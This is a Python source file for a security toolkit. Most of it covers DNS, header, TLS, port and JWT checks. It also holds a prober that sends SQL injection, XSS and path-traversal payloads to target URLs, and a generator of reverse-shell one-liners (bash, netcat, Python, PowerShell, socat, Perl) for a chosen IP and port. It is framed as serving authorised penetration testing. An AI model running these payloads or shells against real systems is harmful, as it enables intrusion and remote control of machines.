"""
SWA AI — Cyber Expert Utility Toolkit
Comprehensive suite of interactive and semi-automatic cybersecurity tools:
- DNS Records & SPF/DMARC Email Security Analyzer
- HTTP Security Headers Evaluator & Letter-Grader (A+ to F)
- SSL/TLS Certificate Deep Inspector & Expiration Tracker
- High-Speed Asynchronous TCP Port Prober & Service Detector
- WHOIS & IP / ASN Threat Intelligence
- Cryptography, Encoding, Hashing & JWT Debugger
- Subnet & CIDR Network Calculator
- Targeted Single-Vector Vulnerability Prober (SQLi, XSS, LFI, SSRF, CORS, Open Redirect)
- Authorized Penetration Testing Shell & Payload Reference Generator
"""

import logging
import asyncio
import base64
import datetime
import hashlib
import html
import ipaddress
import json
import re
import socket
import ssl
import time
from typing import Any
from urllib.parse import parse_qs, quote, unquote, urlencode, urlparse, urlunparse

import httpx

from core import tls_policy
from core.scope_policy import scope_policy
from core.error_sanitizer import safe_error


def _validate_safe_target_url(target_url: str, allow_lab: bool = False) -> str | None:
    """SSRF guard: validates URL scheme and ensures target is not in restricted IP space.

    ``allow_lab`` is an explicit, per-request opt-in that may ONLY be set by a
    caller which has already validated the target through
    ``scope_policy.validate_target(..., explicit_lab_authorization=True)``.
    It relaxes the loopback restriction and nothing else: cloud metadata,
    link-local, RFC1918 and other reserved ranges remain blocked.
    """
    if not target_url or not isinstance(target_url, str):
        return None
    url = target_url.strip()
    if not url.startswith(("http://", "https://")):
        url = f"https://{url}"
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            return None
        is_restr, restr_reason = scope_policy.is_private_or_restricted(parsed.hostname)
        if is_restr:
            if "Metadata" in restr_reason or parsed.hostname == "169.254.169.254":
                return None
            if not (allow_lab and scope_policy.is_lab_target(url)):
                return None
        return urlunparse(parsed)
    except Exception:
        return None


# =====================================================================
# 1. DNS & Email Security (SPF / DMARC) Tool
# =====================================================================
class DNSLookupTool:
    @staticmethod
    async def resolve(domain: str) -> dict[str, Any]:
        """Resolves DNS records and inspects SPF / DMARC email spoofing defenses."""
        # Sanitize domain
        domain = domain.strip().lower()
        if "://" in domain:
            domain = urlparse(domain).hostname or domain
        domain = domain.split("/")[0].split(":")[0]

        results = {
            "domain": domain,
            "timestamp": datetime.datetime.now(datetime.timezone.utc).isoformat(),
            "records": {},
            "email_security": {
                "spf_found": False,
                "spf_record": None,
                "dmarc_found": False,
                "dmarc_record": None,
                "posture": "UNKNOWN",
                "notes": []
            }
        }

        # Try dnspython first if installed
        try:
            import dns.resolver
            resolver = dns.resolver.Resolver()
            resolver.timeout = 3.0
            resolver.lifetime = 3.0

            record_types = ["A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA"]
            for rtype in record_types:
                try:
                    answers = resolver.resolve(domain, rtype)
                    results["records"][rtype] = [str(r).strip('"') for r in answers]
                except Exception:
                    results["records"][rtype] = []

            # Check DMARC at _dmarc.<domain>
            try:
                dmarc_answers = resolver.resolve(f"_dmarc.{domain}", "TXT")
                for r in dmarc_answers:
                    txt = str(r).strip('"')
                    if "v=dmarc1" in txt.lower():
                        results["email_security"]["dmarc_found"] = True
                        results["email_security"]["dmarc_record"] = txt
                        break
            except Exception:
                logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)

        except ImportError:
            # Pure standard library fallback using socket
            results["records"]["A"] = []
            results["records"]["AAAA"] = []
            try:
                loop = asyncio.get_running_loop()
                addr_info = await loop.getaddrinfo(domain, None)
                for item in addr_info:
                    ip = item[4][0]
                    if ":" in ip:
                        if ip not in results["records"]["AAAA"]:
                            results["records"]["AAAA"].append(ip)
                    else:
                        if ip not in results["records"]["A"]:
                            results["records"]["A"].append(ip)
            except Exception as e:
                results["records"]["error"] = safe_error("Database query failed.", e)

        # Inspect TXT records for SPF
        txt_records = results["records"].get("TXT", [])
        for txt in txt_records:
            if "v=spf1" in txt.lower():
                results["email_security"]["spf_found"] = True
                results["email_security"]["spf_record"] = txt
                break

        # Evaluate Email Security Posture
        spf = results["email_security"]["spf_found"]
        dmarc = results["email_security"]["dmarc_found"]
        notes = []

        if spf and dmarc:
            results["email_security"]["posture"] = "EXCELLENT"
            notes.append("Both SPF and DMARC are deployed to prevent domain impersonation.")
        elif spf and not dmarc:
            results["email_security"]["posture"] = "PARTIAL"
            notes.append("SPF record present, but DMARC policy (_dmarc." + domain + ") is missing.")
        elif not spf and dmarc:
            results["email_security"]["posture"] = "PARTIAL"
            notes.append("DMARC is present, but SPF record is missing.")
        else:
            results["email_security"]["posture"] = "VULNERABLE"
            notes.append("Neither SPF nor DMARC is configured. Attackers may spoof emails from this domain.")

        results["email_security"]["notes"] = notes
        return results


# =====================================================================
# 2. HTTP Security Headers Tool
# =====================================================================
class SecurityHeadersTool:
    RECOMMENDED_HEADERS = {
        "strict-transport-security": {
            "name": "Strict-Transport-Security (HSTS)",
            "weight": 20,
            "description": "Enforces HTTPS connections and blocks SSL stripping attacks.",
            "recommendation": "max-age=31536000; includeSubDomains; preload"
        },
        "content-security-policy": {
            "name": "Content-Security-Policy (CSP)",
            "weight": 25,
            "description": "Restricts resource origins to neutralize Cross-Site Scripting (XSS) and data injection.",
            "recommendation": "default-src 'self'; script-src 'self'; object-src 'none';"
        },
        "x-frame-options": {
            "name": "X-Frame-Options",
            "weight": 15,
            "description": "Prevents clickjacking by controlling if the page can be rendered in a <frame> or <iframe>.",
            "recommendation": "DENY or SAMEORIGIN"
        },
        "x-content-type-options": {
            "name": "X-Content-Type-Options",
            "weight": 10,
            "description": "Stops MIME type sniffing attacks.",
            "recommendation": "nosniff"
        },
        "referrer-policy": {
            "name": "Referrer-Policy",
            "weight": 10,
            "description": "Protects sensitive URL parameters and paths from leaking in Referer headers.",
            "recommendation": "strict-origin-when-cross-origin"
        },
        "permissions-policy": {
            "name": "Permissions-Policy",
            "weight": 10,
            "description": "Controls browser features and APIs (geolocation, camera, microphone).",
            "recommendation": "geolocation=(), camera=(), microphone=()"
        },
        "cross-origin-opener-policy": {
            "name": "Cross-Origin-Opener-Policy (COOP)",
            "weight": 5,
            "description": "Isolates browsing context to mitigate Spectre-style side-channel attacks.",
            "recommendation": "same-origin"
        },
        "cross-origin-resource-policy": {
            "name": "Cross-Origin-Resource-Policy (CORP)",
            "weight": 5,
            "description": "Protects sensitive server assets from being embedded by cross-origin attackers.",
            "recommendation": "same-origin"
        }
    }

    LEAK_HEADERS = ["server", "x-powered-by", "x-aspnet-version", "x-runtime"]

    @classmethod
    async def evaluate(cls, target_url: str, allow_lab: bool = False) -> dict[str, Any]:
        """Audits HTTP response headers, grades security posture from A+ to F."""
        safe_url = _validate_safe_target_url(target_url, allow_lab=allow_lab)
        if not safe_url:
            return {
                "target_url": target_url,
                "error": "Target URL is invalid or points to restricted/private IP space",
                "score": 0,
                "grade": "F"
            }

        async with httpx.AsyncClient(**tls_policy.client_kwargs(timeout=8.0, follow_redirects=False)) as client:
            try:
                resp = await client.get(safe_url)
                headers_lower = {k.lower(): v for k, v in resp.headers.items()}
                status_code = resp.status_code
                final_url = str(resp.url)
            except Exception as e:
                return {
                    "target_url": target_url,
                    "error": safe_error("Failed to connect to target.", e),
                    "score": 0,
                    "grade": "F"
                }

        score = 0
        max_score = sum(h["weight"] for h in cls.RECOMMENDED_HEADERS.values())
        header_results = []
        leakage_results = []

        # Check recommended security headers
        for h_key, meta in cls.RECOMMENDED_HEADERS.items():
            present = h_key in headers_lower
            val = headers_lower.get(h_key)
            if present:
                score += meta["weight"]
            header_results.append({
                "header": meta["name"],
                "key": h_key,
                "status": "PASS" if present else "MISSING",
                "value": val,
                "weight": meta["weight"],
                "description": meta["description"],
                "recommendation": meta["recommendation"]
            })

        # Check for information leakage banners
        for l_key in cls.LEAK_HEADERS:
            if l_key in headers_lower:
                leakage_results.append({
                    "header": l_key,
                    "value": headers_lower[l_key],
                    "risk": f"Discloses underlying technology: {headers_lower[l_key]}"
                })
                # Deduct 5 points per banner leak
                score = max(0, score - 5)

        # Normalize score to 100
        normalized_score = int((score / max_score) * 100)

        # Grade calculation
        if normalized_score >= 95:
            grade = "A+"
        elif normalized_score >= 85:
            grade = "A"
        elif normalized_score >= 70:
            grade = "B"
        elif normalized_score >= 50:
            grade = "C"
        elif normalized_score >= 35:
            grade = "D"
        else:
            grade = "F"

        return {
            "target_url": target_url,
            "final_url": final_url,
            "status_code": status_code,
            "score": normalized_score,
            "grade": grade,
            "security_headers": header_results,
            "leakage_headers": leakage_results,
            "all_headers": dict(resp.headers)
        }


# =====================================================================
# 3. SSL / TLS Certificate Inspector Tool
# =====================================================================
class SSLCertificateTool:
    @staticmethod
    async def inspect(target: str, port: int = 443) -> dict[str, Any]:
        """Deep TLS handshake inspection: issuer, validity, SANs, days to expiry."""
        target = target.strip()
        if "://" in target:
            target = urlparse(target).hostname or target
        target = target.split("/")[0].split(":")[0]

        loop = asyncio.get_running_loop()

        def _tls_probe():
            # Read the certificate with the platform's documented TLS policy
            # (see core/tls_policy.py).  A certificate that fails validation
            # is exactly what an inspection has to be able to read, so the
            # probe is allowed to complete without validation -- but the
            # validation outcome is recorded separately and reported below.
            ctx = tls_policy.inspection_context()
            with socket.create_connection((target, port), timeout=6.0) as sock:
                with ctx.wrap_socket(sock, server_hostname=target) as ssock:
                    cert = ssock.getpeercert(binary_form=False)
                    # If binary form needed or cert is empty when verify_mode is NONE:
                    bin_cert = ssock.getpeercert(binary_form=True)
                    tls_version = ssock.version()
                    cipher = ssock.cipher()
                    return cert, bin_cert, tls_version, cipher

        def _verify_tls():
            # Independent, strictly verifying handshake.  Its outcome is the
            # authoritative answer to "is this certificate actually valid?".
            verify_ctx = tls_policy.inspection_context(verify=True)
            try:
                with socket.create_connection((target, port), timeout=6.0) as sock:
                    with verify_ctx.wrap_socket(sock, server_hostname=target) as ssock:
                        ssock.getpeercert(binary_form=True)
                return True, None
            except ssl.SSLCertVerificationError as exc:
                return False, f"Certificate verification failed: {exc.verify_message or exc}"
            except ssl.SSLError as exc:
                return False, safe_error("TLS handshake failed.", exc)
            except OSError as exc:
                return False, safe_error("Connection failed.", exc)

        try:
            cert, bin_cert, tls_version, cipher = await loop.run_in_executor(None, _tls_probe)
        except Exception as e:
            return {
                "target": target,
                "port": port,
                "error": safe_error("TLS connection failed.", e),
                "valid": False
            }

        # Determine whether the certificate would be accepted by a verifying
        # client.  The probe above may succeed precisely *because* it does
        # not verify, so the two results are reported separately.
        verified, verification_error = await loop.run_in_executor(None, _verify_tls)

        # Parse certificate details
        subject_dict = {}
        issuer_dict = {}
        sans = []
        valid_from = None
        valid_to = None
        days_remaining = None
        is_expired = False

        # Try cryptography library if available for full X.509 parsing
        try:
            from cryptography import x509
            from cryptography.hazmat.backends import default_backend
            parsed_cert = x509.load_der_x509_certificate(bin_cert, default_backend())

            for attr in parsed_cert.subject:
                subject_dict[attr.oid._name] = attr.value
            for attr in parsed_cert.issuer:
                issuer_dict[attr.oid._name] = attr.value

            valid_from = parsed_cert.not_valid_before_utc.isoformat()
            valid_to = parsed_cert.not_valid_after_utc.isoformat()
            now = datetime.datetime.now(datetime.timezone.utc)
            delta = parsed_cert.not_valid_after_utc - now
            days_remaining = delta.days
            is_expired = days_remaining < 0

            try:
                san_ext = parsed_cert.extensions.get_extension_for_oid(x509.ExtensionOID.SUBJECT_ALTERNATIVE_NAME)
                sans = san_ext.value.get_values_for_type(x509.DNSName)
            except Exception:
                logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)

        except Exception:
            # Fallback to standard ssl dict parsing if verified or available
            if cert:
                for item in cert.get("subject", []):
                    for k, v in item: subject_dict[k] = v
                for item in cert.get("issuer", []):
                    for k, v in item: issuer_dict[k] = v
                valid_from = cert.get("notBefore")
                valid_to = cert.get("notAfter")
                sans = [v for k, v in cert.get("subjectAltName", []) if k == "DNS"]

        return {
            "target": target,
            "port": port,
            # ``valid`` reflects a strictly verifying handshake, not merely
            # "a certificate was presented".  Previously this was hard-coded
            # to True, so an expired or self-signed certificate was reported
            # as valid.
            "valid": verified and not is_expired,
            "certificate_verified": verified,
            "verification_error": verification_error,
            "tls_version": tls_version,
            "cipher_suite": cipher[0] if cipher else None,
            "cipher_bits": cipher[2] if cipher else None,
            "subject": subject_dict,
            "issuer": issuer_dict,
            "common_name": subject_dict.get("commonName") or subject_dict.get("CN"),
            "issuer_organization": issuer_dict.get("organizationName") or issuer_dict.get("O"),
            "valid_from": valid_from,
            "valid_to": valid_to,
            "days_remaining": days_remaining,
            "is_expired": is_expired,
            "expiring_soon": (days_remaining is not None and 0 <= days_remaining <= 30),
            "san_count": len(sans),
            "sans": sans[:30]
        }


# =====================================================================
# 4. Asynchronous TCP Port Prober Tool
# =====================================================================
class PortProberTool:
    DEFAULT_PORTS = [
        21, 22, 23, 25, 53, 80, 110, 143, 443, 465, 587, 993, 995,
        1433, 1521, 3000, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 8888, 27017
    ]

    PORT_SERVICES = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
        80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 465: "SMTPS",
        587: "SMTP Submission", 993: "IMAPS", 995: "POP3S", 1433: "MSSQL",
        1521: "Oracle", 3000: "Node / WebApp", 3306: "MySQL", 3389: "RDP",
        5432: "PostgreSQL", 5900: "VNC", 6379: "Redis", 8000: "HTTP Dev / Alt",
        8080: "HTTP Proxy / Web", 8443: "HTTPS Alt", 8888: "HTTP Alt", 27017: "MongoDB"
    }

    @classmethod
    async def scan(cls, target: str, ports: list[int] | None = None, timeout: float = 1.5) -> dict[str, Any]:
        """Probes target TCP ports concurrently with banner grab."""
        target = target.strip()
        if "://" in target:
            target = urlparse(target).hostname or target
        target = target.split("/")[0].split(":")[0]

        ports_to_check = ports or cls.DEFAULT_PORTS
        open_ports = []
        closed_ports_count = 0

        async def _check_port(p: int):
            try:
                conn = asyncio.open_connection(target, p)
                reader, writer = await asyncio.wait_for(conn, timeout=timeout)
                banner = ""
                # Attempt fast banner read
                try:
                    writer.write(b"HEAD / HTTP/1.0\r\n\r\n")
                    await writer.drain()
                    raw = await asyncio.wait_for(reader.read(256), timeout=0.8)
                    banner = raw.decode("utf-8", errors="ignore").strip().splitlines()[0] if raw else ""
                except Exception:
                    logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)
                writer.close()
                await writer.wait_closed()

                service = cls.PORT_SERVICES.get(p, "Unknown Service")
                return {"port": p, "state": "OPEN", "service": service, "banner": banner[:80]}
            except Exception:
                return None

        results = await asyncio.gather(*[_check_port(p) for p in ports_to_check], return_exceptions=True)
        for r in results:
            if isinstance(r, dict) and r:
                open_ports.append(r)
            else:
                closed_ports_count += 1

        return {
            "target": target,
            "total_scanned": len(ports_to_check),
            "open_count": len(open_ports),
            "closed_count": closed_ports_count,
            "open_ports": sorted(open_ports, key=lambda x: x["port"])
        }


# =====================================================================
# 5. WHOIS & IP Intelligence Tool
# =====================================================================
class WhoisIpTool:
    @staticmethod
    async def lookup(target: str) -> dict[str, Any]:
        """Queries RDAP / IP Threat Intelligence for domain or IP address."""
        target = target.strip()
        if "://" in target:
            target = urlparse(target).hostname or target
        target = target.split("/")[0].split(":")[0]

        is_ip = bool(re.match(r"^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$", target) or ":" in target)

        # Resolve IP if domain
        resolved_ip = target
        if not is_ip:
            try:
                loop = asyncio.get_running_loop()
                addr_info = await loop.getaddrinfo(target, None)
                resolved_ip = addr_info[0][4][0]
            except Exception:
                logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)

        intel = {
            "query": target,
            "resolved_ip": resolved_ip,
            "is_ip": is_ip,
            "asn": None,
            "org": None,
            "country": None,
            "city": None,
            "isp": None,
            "rdap_source": None
        }

        # Query RDAP
        async with httpx.AsyncClient(timeout=5.0) as client:
            try:
                if is_ip or resolved_ip:
                    try:
                        ip_obj = ipaddress.ip_address(resolved_ip)
                        if not ip_obj.is_private and not ip_obj.is_loopback and not ip_obj.is_link_local:
                            safe_ip = quote(str(ip_obj), safe="")
                            r = await client.get(f"https://rdap.arin.net/registry/ip/{safe_ip}")
                            if r.status_code == 200:
                                data = r.json()
                                intel["rdap_source"] = "ARIN"
                                intel["org"] = data.get("name")
                                for entity in data.get("entities", []):
                                    for vcard in entity.get("vcardArray", [[]])[1]:
                                        if vcard[0] == "fn":
                                            intel["isp"] = vcard[3]
                                            break
                    except Exception:
                        logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)
            except Exception:
                logging.getLogger(__name__).debug("Suppressed exception (audited empty handler)", exc_info=True)

        return intel


# =====================================================================
# 6. Cryptography, Hash & JWT Hub
# =====================================================================
class CryptoEncoderTool:
    @staticmethod
    def encode_decode(text: str, operation: str) -> dict[str, Any]:
        """Encodes or decodes text across Base64, Hex, URL, and HTML entities."""
        text_bytes = text.encode("utf-8", errors="ignore")
        output = ""
        error = None

        try:
            if operation == "base64_encode":
                output = base64.b64encode(text_bytes).decode("utf-8")
            elif operation == "base64_decode":
                output = base64.b64decode(text.strip()).decode("utf-8", errors="replace")
            elif operation == "url_encode":
                output = quote(text)
            elif operation == "url_decode":
                output = unquote(text)
            elif operation == "hex_encode":
                output = text_bytes.hex()
            elif operation == "hex_decode":
                cleaned = re.sub(r"[^0-9a-fA-F]", "", text)
                output = bytes.fromhex(cleaned).decode("utf-8", errors="replace")
            elif operation == "html_encode":
                output = html.escape(text)
            elif operation == "html_decode":
                output = html.unescape(text)
            else:
                error = f"Unknown operation: {operation}"
        except Exception:
            error = f"Operation '{operation}' failed on input."

        return {"input": text, "operation": operation, "output": output, "error": error}

    @staticmethod
    def calculate_hashes(text: str) -> dict[str, Any]:
        """Computes standard cybersecurity cryptographic digests (MD5, SHA1, SHA256, SHA512, NTLM)."""
        b = text.encode("utf-8", errors="ignore")
        
        # NTLM calculation (MD4 of UTF-16LE)
        ntlm_hash = ""
        try:
            ntlm_hash = hashlib.new("md4", text.encode("utf-16le"), usedforsecurity=False).hexdigest()
        except Exception:
            ntlm_hash = "MD4 algorithm not available on this platform"

        return {
            "input": text,
            "length": len(text),
            "md5": hashlib.md5(b, usedforsecurity=False).hexdigest(),
            "sha1": hashlib.sha1(b, usedforsecurity=False).hexdigest(),  # nosemgrep: python.lang.security.insecure-hash-algorithms.insecure-hash-algorithm-sha1 - legacy checksum output, explicitly non-security (usedforsecurity=False)
            "sha256": hashlib.sha256(b).hexdigest(),
            "sha512": hashlib.sha512(b).hexdigest(),
            "ntlm": ntlm_hash
        }

    @staticmethod
    def inspect_jwt(token: str) -> dict[str, Any]:
        """Inspects, decodes, and validates JSON Web Tokens (JWT)."""
        token = token.strip()
        parts = token.split(".")
        if len(parts) != 3:
            return {"error": "Invalid JWT format. Expected 3 base64url segments separated by dots."}

        def _b64url_decode(s: str) -> dict[str, Any]:
            # Add padding
            rem = len(s) % 4
            if rem > 0:
                s += "=" * (4 - rem)
            decoded_bytes = base64.urlsafe_b64decode(s)
            return json.loads(decoded_bytes.decode("utf-8", errors="replace"))

        header = {}
        payload = {}
        try:
            header = _b64url_decode(parts[0])
        except Exception:
            return {"error": "Failed to decode JWT Header: invalid structure or base64url encoding."}

        try:
            payload = _b64url_decode(parts[1])
        except Exception:
            return {"error": "Failed to decode JWT Payload: invalid structure or JSON encoding."}

        # Expiration analysis
        exp_timestamp = payload.get("exp")
        exp_readable = None
        is_expired = False
        if exp_timestamp and isinstance(exp_timestamp, (int, float)):
            exp_date = datetime.datetime.fromtimestamp(exp_timestamp, datetime.timezone.utc)
            exp_readable = exp_date.isoformat()
            is_expired = datetime.datetime.now(datetime.timezone.utc) > exp_date

        iat_timestamp = payload.get("iat")
        iat_readable = None
        if iat_timestamp and isinstance(iat_timestamp, (int, float)):
            iat_readable = datetime.datetime.fromtimestamp(iat_timestamp, datetime.timezone.utc).isoformat()

        # Security check: 'none' algorithm
        alg = header.get("alg", "").lower()
        is_none_alg = (alg == "none")

        return {
            "valid_structure": True,
            "header": header,
            "payload": payload,
            "signature_hex": parts[2],
            "algorithm": header.get("alg"),
            "token_type": header.get("typ", "JWT"),
            "is_none_algorithm": is_none_alg,
            "issued_at": iat_readable,
            "expires_at": exp_readable,
            "is_expired": is_expired,
            "security_warnings": (
                ["CRITICAL: Token algorithm is 'none' (unsigned JWT authentication bypass)!"]
                if is_none_alg else []
            ) + (["Token is EXPIRED"] if is_expired else [])
        }


# =====================================================================
# 7. Subnet & CIDR Network Calculator Tool
# =====================================================================
class SubnetCalculatorTool:
    @staticmethod
    def calculate(cidr_str: str) -> dict[str, Any]:
        """Calculates network range, netmask, usable hosts, and wildcard mask from CIDR notation."""
        cidr_str = cidr_str.strip()
        try:
            net = ipaddress.ip_network(cidr_str, strict=False)
            is_v4 = isinstance(net, ipaddress.IPv4Network)

            total_hosts = net.num_addresses
            usable_hosts = max(0, total_hosts - 2) if is_v4 and net.prefixlen < 31 else total_hosts

            first_ip = str(net.network_address + 1) if is_v4 and net.prefixlen < 31 else str(net.network_address)
            last_ip = str(net.broadcast_address - 1) if is_v4 and net.prefixlen < 31 else str(net.broadcast_address)

            # Wildcard mask for IPv4
            wildcard = ""
            if is_v4:
                netmask_ints = [int(x) for x in str(net.netmask).split(".")]
                wildcard = ".".join(str(255 - x) for x in netmask_ints)

            return {
                "input": cidr_str,
                "version": f"IPv{net.version}",
                "network_address": str(net.network_address),
                "broadcast_address": str(net.broadcast_address) if is_v4 else "N/A",
                "netmask": str(net.netmask),
                "wildcard_mask": wildcard if is_v4 else "N/A",
                "prefix_length": net.prefixlen,
                "total_addresses": total_hosts,
                "usable_hosts": usable_hosts,
                "first_usable_ip": first_ip,
                "last_usable_ip": last_ip,
                "is_private": net.is_private,
                "is_global": net.is_global
            }
        except Exception as e:
            return {"error": safe_error("Invalid CIDR or IP address.", e)}


# =====================================================================
# 8. Targeted Single-Vector Vulnerability Prober (Semi-Auto Mode)
# =====================================================================
class TargetedVulnProberTool:
    @classmethod
    async def probe(cls, target_url: str, vuln_type: str, parameter: str | None = None) -> dict[str, Any]:
        """Instantly tests a specific URL and parameter for a chosen vulnerability vector."""
        if not target_url.startswith(("http://", "https://")):
            target_url = f"https://{target_url}"

        parsed = urlparse(target_url)
        q_params = parse_qs(parsed.query)
        param_name = parameter or (list(q_params.keys())[0] if q_params else "q")

        vuln_type = vuln_type.lower()
        test_payloads = []
        detection_signatures = []

        if vuln_type in ["sqli", "sql_injection"]:
            test_payloads = [
                ("'", "Single quote syntax break"),
                ("1' OR '1'='1", "Classic boolean bypass"),
                ("1 UNION SELECT null,null-- -", "UNION injection probe")
            ]
            detection_signatures = [
                r"you have an error in your sql syntax",
                r"warning: mysql_",
                r"unclosed quotation mark after the character string",
                r"pg_query\(\): query failed",
                r"sqlite3::query\(\):",
                r"ora-01756",
            ]
        elif vuln_type in ["xss", "cross_site_scripting"]:
            unique_mark = f"swaxss_{int(time.time())}"
            test_payloads = [
                (f"<script>{unique_mark}</script>", "Standard script tag reflection"),
                (f"\"><img src=x onerror={unique_mark}>", "Attribute escape reflection")
            ]
            detection_signatures = [unique_mark]
        elif vuln_type in ["lfi", "path_traversal"]:
            test_payloads = [
                ("../../../../etc/passwd", "Linux path traversal"),
                ("..\\..\\..\\windows\\win.ini", "Windows path traversal")
            ]
            detection_signatures = [r"root:.*:0:0:", r"\[extensions\]", r"\[fonts\]"]
        elif vuln_type in ["cors", "cors_misconfig"]:
            # Test custom Origin header
            evil_origin = "https://evil-attacker.example.com"
            safe_target = _validate_safe_target_url(target_url)
            if not safe_target:
                return {
                    "target_url": target_url,
                    "vuln_type": "CORS Misconfiguration",
                    "vulnerable": False,
                    "summary": "Target URL is invalid or points to restricted address space",
                }
            async with httpx.AsyncClient(**tls_policy.client_kwargs(timeout=5.0, follow_redirects=False)) as client:
                try:
                    r = await client.get(safe_target, headers={"Origin": evil_origin})
                    acao = r.headers.get("access-control-allow-origin", "")
                    acac = r.headers.get("access-control-allow-credentials", "")
                    acac_bool = acac.lower() == "true"
                    # Zero False Positive: Wildcard '*' without credentials is standard public CORS, not reflection
                    is_vulnerable = (acao == evil_origin and acac_bool) or (acao == evil_origin) or (acao == "*" and acac_bool)
                    if acao == evil_origin and acac_bool:
                        summary = "CRITICAL: Server dynamically reflects arbitrary Origin headers with credentials: True (CWE-942)!"
                    elif acao == evil_origin:
                        summary = "Server reflects arbitrary Origin headers without credentials (CWE-942)."
                    elif acao == "*" and acac_bool:
                        summary = "Server advertises wildcard '*' with credentials enabled (misconfiguration)."
                    else:
                        summary = "CORS policy correctly restricted or absent."
                    return {
                        "target_url": target_url,
                        "vuln_type": "CORS Misconfiguration",
                        "tested_origin": evil_origin,
                        "vulnerable": is_vulnerable,
                        "access_control_allow_origin": acao,
                        "access_control_allow_credentials": acac,
                        "poc_curl": f"curl -i -H 'Origin: {evil_origin}' '{target_url}'",
                        "summary": summary
                    }
                except Exception as e:
                    return {"target_url": target_url, "error": safe_error("Request failed.", e), "vulnerable": False}

        # Execute tests for parameter-based probes
        async with httpx.AsyncClient(**tls_policy.client_kwargs(timeout=5.0)) as client:
            for probe_val, label in test_payloads:
                params_copy = dict(q_params)
                params_copy[param_name] = [probe_val]
                probe_url = urlunparse(parsed._replace(query=urlencode(params_copy, doseq=True)))

                try:
                    res = await client.get(probe_url)
                    body = res.text
                    for sig in detection_signatures:
                        if re.search(sig, body, re.IGNORECASE):
                            return {
                                "target_url": target_url,
                                "probe_url": probe_url,
                                "parameter": param_name,
                                "vuln_type": vuln_type.upper(),
                                "vulnerable": True,
                                "matched_signature": sig,
                                "payload_used": probe_val,
                                "status_code": res.status_code,
                                "response_snippet": body[:400],
                                "poc_curl": f"curl -i '{probe_url}'",
                                "evidence": f"Server reflected injection signature `{sig}` in HTTP response body."
                            }
                except Exception:
                    continue

        return {
            "target_url": target_url,
            "parameter": param_name,
            "vuln_type": vuln_type.upper(),
            "vulnerable": False,
            "summary": f"No immediate {vuln_type.upper()} vulnerability trigger observed on parameter '{param_name}' with baseline probes."
        }


# =====================================================================
# 9. Authorized Penetration Testing Shell Reference Generator
# =====================================================================
class ReverseShellGeneratorTool:
    @staticmethod
    def generate(ip: str, port: int, shell_type: str = "all") -> dict[str, Any]:
        """Generates standard authorized reverse shell & payload syntax references."""
        ip = ip.strip()
        templates = {
            "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            # nosemgrep: generic.ci.security.bash-reverse-shell.bash_reverse_shell - payload reference for authorized testing; returned as text, never executed
            "bash_read": f"0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196",
            "netcat_openbsd": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
            "netcat_traditional": f"nc -e /bin/sh {ip} {port}",
            "python3": f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"/bin/bash\")'",
            "powershell": f"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()",
            "socat": f"socat TCP:{ip}:{port} EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane",
            "perl": f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"
        }

        if shell_type != "all" and shell_type in templates:
            return {"ip": ip, "port": port, "type": shell_type, "command": templates[shell_type]}

        return {"ip": ip, "port": port, "templates": templates}
